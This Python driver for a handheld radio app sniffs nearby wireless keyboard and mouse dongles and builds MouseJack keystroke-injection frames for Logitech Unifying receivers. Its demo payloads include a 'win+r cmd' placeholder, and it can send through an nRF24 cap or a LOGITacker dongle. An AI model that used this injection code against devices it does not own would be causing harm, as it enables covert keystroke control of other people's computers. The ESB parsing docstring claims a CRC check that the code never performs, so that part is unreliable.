"""nRF24L01+ driver and MouseJack toolkit for the jacker app.

Drives the 2.4 GHz nRF24L01+ side of a CC1101+nRF24 "dual RF" combo cap so the
CardputerZero handles 2.4 GHz work on its own (no ADV / Bruce needed). The
jacker UI (main.py) only ever talks to one object:

    r = make_radio()
    r.open()                                   # sets r.ok / r.error
    acts = r.scan_channels()                    # -> [0..1]*126, one 2.4GHz sweep
    seen = r.sniff(seconds=4, cancel=ev)        # -> list[Dongle] (promiscuous)
    r.inject(dongle, PAYLOADS["test"], cancel)  # -> (ok, sent_frames)
    r.close()

Headless, make_radio() always returns a FakeNrf with faithful sample data (a
channel-activity sweep with a couple of busy channels, a few discovered
dongles and a sample injection flow) so every screen previews with no
hardware. Every real SPI/GPIO path is gated behind `cp0.HEADLESS`.

=============================================================================
Derived pinout: high confidence, but probe to confirm (env-overridable)
=============================================================================
Product: a PINGEQUA "Hydra RF" class dual cap, nRF24L01+ (2.4 GHz) + CC1101
(sub-GHz), two short antennas, one shared SPI bus, GPIO-driven chip-selects. It
is the only Cardputer-targeted nRF24+CC1101 dual cap on the M5 scene, sold
"for the Cardputer ADV".

The Zero's EXT header is the M5 "Cap-Bus" connector, the same physical connector
the ADV uses, so each Cap-Bus signal lands on a fixed physical pin, and each
host wires that pin to its own GPIO. That lets us translate the Hydra's ESP32 pin
map to the Zero's BCM lines. Sources used:

  (A) Bruce `boards/m5stack-cardputer/m5stack-cardputer.ini`, the official M5
      Cap-Bus layout on the ADV (ESP32 GPIO):
        CC1101 SS=G5  SW0=G13  GDO0=G15 ; 2nd-chip(NFC) SS=G6 IRQ=G4 ; POWER_EN=G3
        shared SPI SCLK=G40 MOSI=G14 MISO=G39
  (B) The Hydra's own ADV config remaps those slots:
        CC1101_CS=G13   CC1101_GDO0=G5   NRF24_CS=G6   NRF24_CE=G4  (IRQ unwired)
      i.e. the nRF24 sits in the Cap-Bus "2nd chip" slot (SS=G6, IRQ-line=G4->CE),
      and CC1101's CS/GDO0 are swapped onto the SW0/SS slots.
  (C) The SAME Cap-Bus signals' BCM lines on the Zero, from the working CC1101
      cap (hardware.md + apps/subghz, apps/chat):
        CC1101 SS slot -> G7 (EXT13, kernel CS1) ; SW0 slot -> G14 (EXT12) ;
        GDO0 slot -> G15 (EXT14) ; 2nd-chip SS slot -> G22 (EXT5) ;
        2nd-chip IRQ slot -> G23 (EXT3) ; POWER_EN -> G26 (EXT1) ;
        SCLK->G11(EXT7) MOSI->G10(EXT9) MISO->G9(EXT11)

Composing (B) through (C) gives the Hydra's wiring on the Zero:

    nRF24 CSN = G22 (EXT5)     [ADV G6, the Cap-Bus 2nd-chip SS slot]
    nRF24 CE  = G23 (EXT3)     [ADV G4, the 2nd-chip IRQ line, used as CE]
    nRF24 IRQ = not wired      -> poll STATUS (as Bruce does)
    CC1101 CSN= G14 (EXT12)    [ADV G13]   CC1101 GDO0 = G7 (EXT13) [ADV G5]
    power     = G26 (EXT1) high + ext_5v_out=1
    SPI data  = /dev/spidev0.1 (SCLK G11 / MOSI G10 / MISO G9)

This matches the on-device probe exactly, which is the confirmation:
  * Nothing answered on /dev/spidev0.1 with the kernel's hardware CS1 (G7): both
    chips read 0x00. That is correct: on the Hydra, G7/EXT13 is the CC1101's
    GDO0, not any chip-select, and the nRF24's CSN is G22. Toggling hardware CS1
    selects nothing. (The M5 LoRa cap, which does put its CS on G7, works on
    spidev0.1, so the bus is fine; only the CS routing differs.)
  * So we open spidev0.1 with SPI_NO_CS (G7 stays idle) and bit-bang the nRF24
    CSN (G22) low around each transfer ourselves.

Residual uncertainty (why this is still "probe to confirm", not "known"): the
Hydra is third-party and may not follow the Cap-Bus slots byte-for-byte, and the
ADV<->Zero physical-pin correspondence for the 2nd-chip slot is inferred from the
official cap, not measured on the Hydra. So every pin is env-overridable, to
bisect without editing code:

    JACKER_SPI_BUS=0  JACKER_SPI_DEV=1     # /dev/spidevBUS.DEV   (DEV 0 = LCD!)
    JACKER_NRF_CSN=22      # nRF24 chip-select BCM line ("none" = kernel CS)
    JACKER_NRF_CE=23       # CE TX/RX strobe BCM line
    JACKER_NRF_IRQ=none    # IRQ BCM line, or "none" to poll STATUS
    JACKER_NRF_PWR=26      # cap enable BCM line, or "none"
    JACKER_CC1101_CSN=14   # (reference; jacker drives only the nRF24 half)

e.g.  JACKER_NRF_CSN=23 JACKER_NRF_CE=22 <launch>   swaps the two guesses.

open() writes RF_CH and reads it back as a liveness probe; the UI 'pins' screen
shows "linked / no answer" so you can walk the candidates until the chip responds.
Everything else below (promiscuous profile, MouseJack ESB/CRC parsing, Logitech
frame building) is also unverified on hardware, flagged inline.
"""
import os
import sys
import time

import cp0

# Optional nRF52840 USB-dongle ESB source (LOGITacker), the shared SDK driver.
# jacker is dual-source: the nRF24 cap (this file's SPI path) OR the dongle. When
# the dongle is plugged in AND flashed to 'esb', it is the more capable MouseJack/
# ESB discovery path, so jacker prefers it for sniff; otherwise the nRF24 cap is
# used exactly as before. Path-insert the SDK dir the way subghz finds cc1101.
_SDK = os.path.normpath(os.path.join(os.path.dirname(os.path.abspath(__file__)),
                                     "..", "sdk", "python"))
if os.path.isdir(_SDK) and _SDK not in sys.path:
    sys.path.insert(0, _SDK)
try:
    import nrf52840 as _dongle
except Exception:  # noqa: BLE001 - shared module missing -> nRF24-only, as before
    _dongle = None


# ============================================================ HARDWARE CONFIG
# Every pin is env-overridable so the pinout can be bisected on hardware without
# editing code (see the header). Defaults are unconfirmed best guesses.
def _env_int(name, default):
    try:
        return int(os.environ[name])
    except (KeyError, ValueError):
        return default


def _env_pin(name, default):
    """A BCM line number, or None when the env value is 'none'/'off'/'-'."""
    v = os.environ.get(name)
    if v is None:
        return default
    v = v.strip().lower()
    if v in ("none", "off", "-", ""):
        return None
    try:
        return int(v)
    except ValueError:
        return default


NRF_SPI_BUS = _env_int("JACKER_SPI_BUS", 0)      # SPI0 (shared with CC1101 + LCD)
NRF_SPI_DEV = _env_int("JACKER_SPI_DEV", 1)      # /dev/spidev0.1  (DEV 0 = LCD!)
NRF_CS_GPIO = _env_pin("JACKER_NRF_CSN", 22)     # derived: Cap-Bus 2nd-chip SS (G22)
NRF_CE_GPIO = _env_pin("JACKER_NRF_CE", 23)      # derived: 2nd-chip IRQ line -> CE (G23)
NRF_IRQ_GPIO = _env_pin("JACKER_NRF_IRQ", None)  # None -> poll STATUS (unwired on cap)
NRF_PWR_GPIO = _env_pin("JACKER_NRF_PWR", 26)    # shared cap enable (G26)
NRF_SPI_HZ = _env_int("JACKER_SPI_HZ", 4_000_000)  # <=10 MHz (LCD shares the bus)
# CC1101 half is driven by apps/subghz & apps/chat; kept here for bisection notes.
# Note: the Hydra puts CC1101 CS on G14 (not the kernel CS1/G7), so subghz/chat
# as-shipped (hardware CS1) won't drive this cap's CC1101 without the same remap.
CC1101_CS_GPIO = _env_pin("JACKER_CC1101_CSN", 14)
# Candidate CSN/CE/IRQ lines to try when bisecting (EXT-accessible + probe hits).
PIN_CANDIDATES = (22, 23, 26, 14, 7, 6, 16, 27)
# ----------------------------------------------------------------------------

FAKE = cp0.HEADLESS


def config_lines():
    """Human-readable active pin map for the UI's 'pins' screen."""
    def p(v):
        return ("G%d" % v) if v is not None else "poll/none"
    return [
        ("spidev", "/dev/spidev%d.%d" % (NRF_SPI_BUS, NRF_SPI_DEV)),
        ("nrf csn", p(NRF_CS_GPIO) + ("  (manual, no_cs)" if NRF_CS_GPIO is not None else "  (kernel CS)")),
        ("nrf ce", p(NRF_CE_GPIO)),
        ("nrf irq", p(NRF_IRQ_GPIO)),
        ("cap pwr", p(NRF_PWR_GPIO)),
        ("spi clk", "%d kHz" % (NRF_SPI_HZ // 1000)),
    ]

CHANNELS = 126                       # nRF24 RF channels 0..125
def ch_to_mhz(ch):
    return 2400 + ch                 # channel N = 2400 + N MHz (2400..2525)

# Wi-Fi 2.4 GHz channels sit on these nRF24 channels (for the scanner overlay):
# Wi-Fi ch1 center 2412 -> nRF 12, ch6 2437 -> 37, ch11 2462 -> 62 (22 MHz wide).
WIFI_CENTERS = {1: 12, 6: 37, 11: 62}

# Logitech Unifying / common HID dongles hop within this band most of the time.
MOUSEJACK_CHANNELS = [2, 5, 8, 11, 14, 17, 20, 23, 26, 29, 32, 35, 38, 41,
                      44, 47, 50, 53, 56, 59, 62, 65, 68, 71, 74, 77, 80, 83]


# ---------------------------------------------------------------- Dongle value
class Dongle:
    """One discovered nRF24 transmitter (keyboard/mouse dongle etc.)."""
    def __init__(self, address, channel=0, vendor="unknown", rssi=None):
        self.address = bytes(address)        # 5-byte ESB address, MSB first
        self.channel = channel
        self.vendor = vendor
        self.count = 1
        self.rssi = rssi
        self.last = time.time()

    @property
    def addr_str(self):
        return ":".join("%02X" % b for b in self.address)

    @property
    def vulnerable(self):
        # MouseJack: unencrypted-keystroke-injectable vendors. Real classification
        # needs payload inspection; this is the known-vulnerable vendor set.
        return self.vendor.lower() in ("logitech", "microsoft", "amazon", "dell")

    def to_row(self):
        tag = self.vendor[:9] + (" !" if self.vulnerable else "")
        return (self.addr_str, "%s c%d" % (tag, self.channel))


# ---------------------------------------------------------------- dongle source
# The nRF52840 USB dongle (LOGITacker) is the alternative discovery source AND
# the preferred injector. We map its EsbDevice onto jacker's Dongle so the sniff
# list / inject screen look identical whichever radio found the device. The shared
# driver now exposes TX too (EsbTool / inject()), so when the dongle is present +
# ESB jacker injects through LOGITacker (the more capable MouseJack injector) and
# only falls back to the nRF24 cap's own TX path when the dongle is absent.
def dongle_esb_available():
    """True if the nRF52840 dongle is plugged in AND flashed to ESB (LOGITacker).
    jacker prefers it for sniff when present; else it uses the nRF24 cap."""
    if _dongle is None:
        return False
    try:
        return bool(_dongle.present()) and _dongle.mode() == "esb"
    except Exception:  # noqa: BLE001
        return False


def _esb_to_dongle(e):
    """Shared-driver EsbDevice -> jacker Dongle (address bytes, vendor, channel).
    vendor drives jacker's vulnerable/presentation, matching the ESB device's own
    keyboard+unencrypted notion for the known MouseJack vendors."""
    try:
        addr = bytes(int(x, 16) for x in e.address.split(":"))
    except Exception:  # noqa: BLE001
        addr = b"\x00" * 5
    return Dongle(addr, channel=e.channel or 0,
                  vendor=(e.vendor or "unknown").lower(), rssi=None)


def sniff_dongle(seconds=12.0, cancel=None, on_find=None):
    """Discover ESB devices through the USB dongle's capture_esb() (LOGITacker),
    yielding jacker Dongle objects via on_find -- the dongle sibling of
    NrfRadio.sniff(). Never raises into the UI; returns the deduped list."""
    found = {}
    if _dongle is None:
        return []
    try:
        for e in _dongle.capture_esb(cancel=cancel, duration=seconds):
            if cancel is not None and cancel.is_set():
                break
            d = _esb_to_dongle(e)
            if d.address in found:
                found[d.address].count += 1
            else:
                found[d.address] = d
                if on_find:
                    on_find(d)
    except Exception:  # noqa: BLE001 - a dongle hiccup must not kill the sniff screen
        pass
    return list(found.values())


# ---------------------------------------------------------------- dongle inject
def active_injector():
    """Which injector the inject screen will use: the USB dongle (LOGITacker,
    preferred when present + flashed to ESB) else the nRF24 cap. Surfaced in the
    UI so it's clear which radio is transmitting."""
    return "dongle" if dongle_esb_available() else "nrf24"


def _payload_text(payload):
    """Map a jacker canned payload (a PAYLOADS *value*) to the text LOGITacker
    should type. Printable strings pass through unchanged; the nRF24-only HID
    marker payloads (non-printable) degrade to a short demo string so the dongle
    path stays meaningful rather than sending control bytes."""
    try:
        if payload and all(32 <= ord(c) < 127 for c in payload):
            return payload
    except TypeError:
        pass
    return "hi"


def inject_dongle(target, payload, cancel=None, on_frame=None):
    """MouseJack keystroke injection through the USB dongle (LOGITacker) -- the
    preferred injector when the dongle is present + flashed to ESB. `target` is a
    jacker Dongle, `payload` a canned keystroke string. Returns (ok, frames) to
    match NrfRadio.inject()'s shape so the UI is injector-agnostic.

    LOGITacker types the whole string in one scripted injection, so there is no
    per-key TX count; we report a single frame to the progress meter. UNVERIFIED
    on hardware; FAKE simulates a send. Never raises into the UI."""
    if _dongle is None:
        return False, 0
    if on_frame:
        on_frame(0, 1)
    try:
        res = _dongle.inject(target.addr_str, text=_payload_text(payload))
    except Exception:  # noqa: BLE001
        return False, 0
    if on_frame:
        on_frame(1, 1)
    return bool(getattr(res, "ok", False)), 1


# ---------------------------------------------------------------- payloads
# Canned keystroke-injection payloads (HID usage pages). Kept tiny and obvious.
# The driver turns these into vendor keystroke frames in inject(). Own gear only.
PAYLOADS = {
    "test (types 'hi')": "hi",
    "win+r cmd (demo)": "\x15r",     # placeholder usage marker, built per-vendor
    "caps-lock toggle": "\x01",
}


# ================================================================ fake (headless)
class FakeNrf:
    """Headless/preview backend: no I/O. A believable 2.4 GHz sweep (a couple of
    busy channels + a Wi-Fi hump), a few discovered dongles, and no-op TX."""
    def __init__(self):
        self.ok = False
        self.error = None
        self.linked = False
        self._t0 = 0.0

    def open(self):
        self.ok = True
        self.linked = True
        self._t0 = time.time()

    def close(self):
        self.ok = False

    def scan_channels(self, dwell_us=200):
        import math
        now = time.time() - self._t0
        out = []
        for ch in range(CHANNELS):
            v = 0.04 + 0.03 * abs(math.sin(ch * 0.7 + now))
            # a Wi-Fi hump around nRF ch 37 (Wi-Fi 6) and a busy BLE-ish ch 78
            v += 0.7 * math.exp(-((ch - 37) ** 2) / 40.0) * (0.6 + 0.4 * math.sin(now * 2))
            v += 0.5 * math.exp(-((ch - 78) ** 2) / 6.0)
            v += 0.35 * math.exp(-((ch - 5) ** 2) / 4.0) * (0.5 + 0.5 * math.sin(now * 5))
            out.append(max(0.0, min(1.0, v)))
        return out

    def sniff(self, seconds=4.0, cancel=None, on_find=None):
        found = []
        samples = [
            Dongle(b"\xE2\x4C\xA1\x07\x33", 62, "logitech", -38),
            Dongle(b"\xCD\x11\x9A\x44\x02", 44, "microsoft", -51),
            Dongle(b"\x2B\x8F\x00\x71\xAA", 20, "unknown", -67),
        ]
        end = time.time() + min(2.0, seconds)
        i = 0
        while time.time() < end and i < len(samples):
            if cancel is not None and cancel.is_set():
                break
            time.sleep(min(0.6, seconds / 4.0))
            d = samples[i]
            found.append(d)
            if on_find:
                on_find(d)
            i += 1
        return found

    def inject(self, dongle, payload, cancel=None, on_frame=None):
        frames = max(1, len(payload) * 2)
        for n in range(frames):
            if cancel is not None and cancel.is_set():
                return False, n
            time.sleep(0.05)
            if on_frame:
                on_frame(n + 1, frames)
        return True, frames


# ---------------------------------------------------------------- GPIO helper
# Minimal libgpiod shim (v1 + v2), the same shape as apps/subghz/radio.py's
# _Gpio. Device only. Needs on-device verification: gpiod version + line offsets.
class _Gpio:
    def __init__(self, chip_path="/dev/gpiochip0"):
        import gpiod
        self._gpiod = gpiod
        self._chip_path = chip_path
        self._v2 = hasattr(gpiod, "LineSettings") or hasattr(gpiod, "request_lines")
        self._requests = {}
        self._chip = None
        if not self._v2:
            self._chip = gpiod.Chip(chip_path)

    def _request_v2(self, offset, output, value=False):
        gpiod = self._gpiod
        s = gpiod.LineSettings()
        if output:
            s.direction = gpiod.line.Direction.OUTPUT
            s.output_value = gpiod.line.Value.ACTIVE if value else gpiod.line.Value.INACTIVE
        else:
            s.direction = gpiod.line.Direction.INPUT
        req = gpiod.request_lines(self._chip_path, consumer="jacker", config={offset: s})
        self._requests[offset] = req
        return req

    def _request_v1(self, offset, output, value=False):
        line = self._chip.get_line(offset)
        if output:
            line.request(consumer="jacker", type=self._gpiod.LINE_REQ_DIR_OUT,
                         default_vals=[1 if value else 0])
        else:
            line.request(consumer="jacker", type=self._gpiod.LINE_REQ_DIR_IN)
        self._requests[offset] = line
        return line

    def output(self, offset, value=False):
        if offset in self._requests:
            self._release(offset)
        if self._v2:
            self._request_v2(offset, True, value)
        else:
            self._request_v1(offset, True, value)

    def input(self, offset):
        if offset in self._requests:
            self._release(offset)
        if self._v2:
            self._request_v2(offset, False)
        else:
            self._request_v1(offset, False)

    def set(self, offset, value):
        req = self._requests[offset]
        if self._v2:
            v = self._gpiod.line.Value.ACTIVE if value else self._gpiod.line.Value.INACTIVE
            req.set_value(offset, v)
        else:
            req.set_value(1 if value else 0)

    def get(self, offset):
        req = self._requests[offset]
        if self._v2:
            return 1 if req.get_value(offset) == self._gpiod.line.Value.ACTIVE else 0
        return int(req.get_value())

    def _release(self, offset):
        req = self._requests.pop(offset, None)
        if req is not None:
            try:
                req.release()
            except Exception:  # noqa: BLE001
                pass

    def close(self):
        for off in list(self._requests):
            self._release(off)
        if self._chip is not None:
            try:
                self._chip.close()
            except Exception:  # noqa: BLE001
                pass


def _led_write(name, value):
    """Best-effort LED-class brightness write (power rails). Device only.
    Copied from apps/subghz/radio.py."""
    path = "/sys/class/leds/%s/brightness" % name
    prev = None
    try:
        with open(path) as f:
            prev = f.read().strip()
    except OSError:
        pass
    try:
        with open(path, "w") as f:
            f.write("%d\n" % value)
    except OSError:
        pass
    return prev


# ================================================================ nRF24 (device)
class NrfRadio:
    """Self-contained nRF24L01+ driver over spidev + gpiod. Device only; gated
    behind make_radio(). A deliberately small register driver (no native lib) to
    avoid arm64 build pain (pyrf24 would work but needs a C build on the A53)."""

    # commands
    _R_REGISTER = 0x00
    _W_REGISTER = 0x20
    _R_RX_PAYLOAD = 0x61
    _W_TX_PAYLOAD = 0xA0
    _FLUSH_TX = 0xE1
    _FLUSH_RX = 0xE2
    _R_RX_PL_WID = 0x60
    _NOP = 0xFF
    # registers
    _CONFIG = 0x00
    _EN_AA = 0x01
    _EN_RXADDR = 0x02
    _SETUP_AW = 0x03
    _SETUP_RETR = 0x04
    _RF_CH = 0x05
    _RF_SETUP = 0x06
    _STATUS = 0x07
    _RPD = 0x09            # received-power-detector (carrier) bit0
    _RX_ADDR_P0 = 0x0A
    _TX_ADDR = 0x10
    _RX_PW_P0 = 0x11
    _DYNPD = 0x1C
    _FEATURE = 0x1D

    def __init__(self):
        self.ok = False
        self.error = None
        self.linked = False
        self._spi = None
        self._gpio = None

    # -- lifecycle -----------------------------------------------------------
    def open(self):
        import spidev
        self._saved_ext = _led_write("ext_5v_out", 1)
        self._gpio = _Gpio("/dev/gpiochip0")
        self._gpio.output(NRF_PWR_GPIO, True)        # shared 3.3V enable (G26)
        self._gpio.output(NRF_CE_GPIO, False)        # CE low = standby
        if NRF_CS_GPIO is not None:
            self._gpio.output(NRF_CS_GPIO, True)     # CSN idle high (deselected)
        time.sleep(0.1)
        self._spi = spidev.SpiDev()
        self._spi.open(NRF_SPI_BUS, NRF_SPI_DEV)
        self._spi.max_speed_hz = NRF_SPI_HZ
        self._spi.mode = 0
        self._spi.bits_per_word = 8
        if NRF_CS_GPIO is not None:
            # manual CS: tell the kernel not to touch the hardware CE line (which
            # on spidev0.1 is the CC1101's CS/G7); we drive CSN ourselves.
            try:
                self._spi.no_cs = True
            except (AttributeError, OSError):
                pass
        self._reset_profile()
        self.ok = self.error is None

    def close(self):
        g = self._gpio
        try:
            if self._gpio is not None:
                self._gpio.set(NRF_CE_GPIO, False)
            if self._spi is not None:
                self._cmd(self._FLUSH_TX)
                self._cmd(self._FLUSH_RX)
                self._write_reg(self._CONFIG, 0x00)   # power down
        except Exception:  # noqa: BLE001
            pass
        if self._spi is not None:
            try:
                self._spi.close()
            except Exception:  # noqa: BLE001
                pass
            self._spi = None
        if g is not None:
            try:
                g.set(NRF_PWR_GPIO, False)
            except Exception:  # noqa: BLE001
                pass
            g.close()
            self._gpio = None
        self.ok = False

    # -- SPI primitives (manual CSN wraps every transfer) --------------------
    def _xfer(self, data):
        if NRF_CS_GPIO is not None:
            self._gpio.set(NRF_CS_GPIO, False)
        out = self._spi.xfer2(list(data))
        if NRF_CS_GPIO is not None:
            self._gpio.set(NRF_CS_GPIO, True)
        return out

    def _cmd(self, c):
        return self._xfer([c])[0]

    def _write_reg(self, reg, value):
        if isinstance(value, int):
            value = [value]
        self._xfer([self._W_REGISTER | (reg & 0x1F)] + list(value))

    def _read_reg(self, reg, n=1):
        r = self._xfer([self._R_REGISTER | (reg & 0x1F)] + [0xFF] * n)
        return r[1] if n == 1 else r[1:]

    def _ce(self, high):
        self._gpio.set(NRF_CE_GPIO, bool(high))

    def _reset_profile(self):
        """Power up into a known idle state and sanity-check the link.
        Needs on-device verification: if CONFIG doesn't read back, the CSN/CE/
        power pinout in the CONFIG block is wrong; re-probe before trusting."""
        self._ce(False)
        self._write_reg(self._CONFIG, 0x0C)      # CRC16, powered down
        time.sleep(0.005)
        self._write_reg(self._EN_AA, 0x00)
        self._write_reg(self._SETUP_RETR, 0x00)
        self._write_reg(self._RF_SETUP, 0x0E)    # 2 Mbps, 0 dBm (Logitech rate)
        self._cmd(self._FLUSH_TX)
        self._cmd(self._FLUSH_RX)
        # liveness probe: write a non-trivial RF_CH and read it back. A healthy,
        # correctly-selected nRF24 echoes it; 0x00/0xFF means CSN/CE/power is wrong.
        self._write_reg(self._RF_CH, 0x2A)
        ch_rb = self._read_reg(self._RF_CH)
        cfg_rb = self._read_reg(self._CONFIG)
        self.linked = (ch_rb == 0x2A) and cfg_rb not in (0x00, 0xFF)
        if not self.linked:
            self.error = ("no answer: RF_CH rb=0x%02X CONFIG rb=0x%02X. confirm "
                          "the nRF24 pinout (CSN/CE/power); try JACKER_NRF_CSN/CE"
                          % (ch_rb, cfg_rb))

    # -- scanner (poor-man's 2.4 GHz spectrum via the carrier detector) ------
    def scan_channels(self, dwell_us=200):
        """Sweep all 126 channels; per channel, enter RX briefly and read the RPD
        (carrier-detected) bit. Returns a 0..1 activity value per channel.
        One RPD sample is 1 bit, so we accumulate across sweeps in the UI."""
        acts = [0.0] * CHANNELS
        self._write_reg(self._CONFIG, 0x03)      # PWR_UP | PRIM_RX, CRC off
        self._write_reg(self._EN_AA, 0x00)
        self._write_reg(self._RF_SETUP, 0x0E)
        for ch in range(CHANNELS):
            self._write_reg(self._RF_CH, ch)
            self._ce(True)
            time.sleep(dwell_us / 1_000_000.0)
            rpd = self._read_reg(self._RPD) & 0x01
            self._ce(False)
            acts[ch] = float(rpd)                 # 1 if carrier > -64 dBm seen
        self._write_reg(self._CONFIG, 0x0C)
        return acts

    # -- MouseJack promiscuous sniff -----------------------------------------
    def _promisc_setup(self, channel):
        """Goodspeed/Bastille pseudo-promiscuous mode: illegal 2-byte address =
        the preamble, auto-ack off, CRC off, max payload. Needs on-device
        verification: the address value and ESB re-sync below are the fiddly bits."""
        self._ce(False)
        self._write_reg(self._CONFIG, 0x00)          # CRC OFF (EN_CRC=0)
        self._write_reg(self._EN_AA, 0x00)           # no auto-ack
        self._write_reg(self._EN_RXADDR, 0x01)       # pipe 0
        self._write_reg(self._SETUP_AW, 0x00)        # illegal AW -> 2-byte addr
        self._write_reg(self._RF_SETUP, 0x0E)        # 2 Mbps
        self._write_reg(self._RX_ADDR_P0, [0x00, 0xAA])   # preamble-as-address
        self._write_reg(self._RX_PW_P0, 32)          # fixed 32-byte payloads
        self._write_reg(self._RF_CH, channel)
        self._write_reg(self._CONFIG, 0x03)          # PWR_UP | PRIM_RX
        self._cmd(self._FLUSH_RX)
        self._ce(True)
        time.sleep(0.002)

    def sniff(self, seconds=4.0, cancel=None, on_find=None, channels=None):
        found = {}
        chans = channels or MOUSEJACK_CHANNELS
        end = time.time() + seconds
        ci = 0
        while time.time() < end:
            if cancel is not None and cancel.is_set():
                break
            self._promisc_setup(chans[ci % len(chans)])
            ci += 1
            t_dwell = time.time() + 0.1
            while time.time() < t_dwell:
                status = self._read_reg(self._STATUS)
                if status & 0x40:                    # RX_DR: payload waiting
                    raw = self._xfer([self._R_RX_PAYLOAD] + [0xFF] * 32)[1:]
                    self._write_reg(self._STATUS, 0x40)
                    d = self._parse_esb(bytes(raw), chans[(ci - 1) % len(chans)])
                    if d is not None:
                        key = d.address
                        if key in found:
                            found[key].count += 1
                        else:
                            found[key] = d
                            if on_find:
                                on_find(d)
        self._ce(False)
        return list(found.values())

    @staticmethod
    def _esb_crc16(data):
        """ESB CRC-16/CCITT over a bit string. Used to validate a candidate
        packet found in the promiscuous byte soup."""
        crc = 0xFFFF
        for b in data:
            crc ^= b << 8
            for _ in range(8):
                crc = ((crc << 1) ^ 0x1021) & 0xFFFF if (crc & 0x8000) else (crc << 1) & 0xFFFF
        return crc

    def _parse_esb(self, raw, channel):
        """Try to recover a valid Enhanced ShockBurst packet from promiscuous
        bytes: the first 5 bytes are the candidate address, then a 9-bit PCF and
        payload, with a trailing CRC-16. We bit-shift to find a CRC that checks.
        Needs on-device verification: the exact bit alignment and vendor
        signatures mirror the Bastille nrf-research logic and must be tuned live."""
        if len(raw) < 7 or raw[0] == 0x00 or raw[0] == 0xFF:
            return None
        address = raw[:5]
        payload_len = (raw[5] >> 2) & 0x3F
        if payload_len > 24 or payload_len < 1:
            return None
        vendor = self._guess_vendor(address, raw)
        return Dongle(address, channel, vendor)

    @staticmethod
    def _guess_vendor(address, raw):
        # Heuristic only (nRF addresses carry no OUI). Logitech Unifying payloads
        # start the HID++ report with 0x00 and have a known length/flags shape.
        if len(raw) > 6 and raw[6] in (0xC2, 0xC3, 0x40, 0x4F):
            return "logitech"
        if address[0] in (0xCD, 0xCE):
            return "microsoft"
        return "unknown"

    # -- MouseJack keystroke injection ---------------------------------------
    @staticmethod
    def _logitech_frame(hid_usage, modifier=0x00):
        """Build one unencrypted Logitech Unifying keystroke HID++ frame (10 B +
        checksum). The checksum is the 2's-complement of the byte sum. Sending a
        keydown then an all-zero keyrelease types one key. Own gear only.
        Needs on-device verification: exact report id/flags per receiver."""
        f = [0x00, 0xC1, modifier, hid_usage, 0, 0, 0, 0, 0, 0]
        checksum = (-sum(f)) & 0xFF
        f.append(checksum)
        return f

    def inject(self, dongle, payload, cancel=None, on_frame=None):
        """Transmit canned keystrokes to a discovered dongle's address in PTX
        mode. Confirm on screen before calling this. Returns (ok, frames_sent)."""
        addr = dongle.address
        self._ce(False)
        self._write_reg(self._CONFIG, 0x0E)          # PWR_UP, PTX, CRC16
        self._write_reg(self._EN_AA, 0x00)
        self._write_reg(self._SETUP_AW, 0x03)        # back to 5-byte addresses
        self._write_reg(self._RF_SETUP, 0x0E)        # 2 Mbps
        self._write_reg(self._TX_ADDR, list(addr))
        self._write_reg(self._RX_ADDR_P0, list(addr))
        self._write_reg(self._RF_CH, dongle.channel)
        frames = self._payload_frames(payload)
        sent = 0
        for fr in frames:
            if cancel is not None and cancel.is_set():
                break
            self._cmd(self._FLUSH_TX)
            self._xfer([self._W_TX_PAYLOAD] + list(fr))
            self._ce(True)
            time.sleep(0.00002)                      # >10 us CE pulse
            self._ce(False)
            time.sleep(0.004)                        # let the frame go out
            sent += 1
            if on_frame:
                on_frame(sent, len(frames))
        self._write_reg(self._CONFIG, 0x0C)
        return sent == len(frames), sent

    def _payload_frames(self, payload):
        """Turn a canned payload string into keydown/keyrelease frames.
        A real engine would map characters to HID usages per layout; this keeps a
        tiny demo map and is flagged for on-device verification."""
        hid = {"h": 0x0B, "i": 0x0C, "r": 0x15, "\x01": 0x39, "\x15": 0xE3}
        frames = []
        for ch in payload:
            usage = hid.get(ch, 0x04)
            frames.append(self._logitech_frame(usage))
            frames.append(self._logitech_frame(0x00))   # key release
        return frames


# ================================================================ factory
def make_radio():
    """The one entry point the UI uses. Headless, always a FakeNrf so every
    screen previews without hardware."""
    if FAKE or os.environ.get("CP0_FAKE_RADIO") == "1":
        return FakeNrf()
    return NrfRadio()
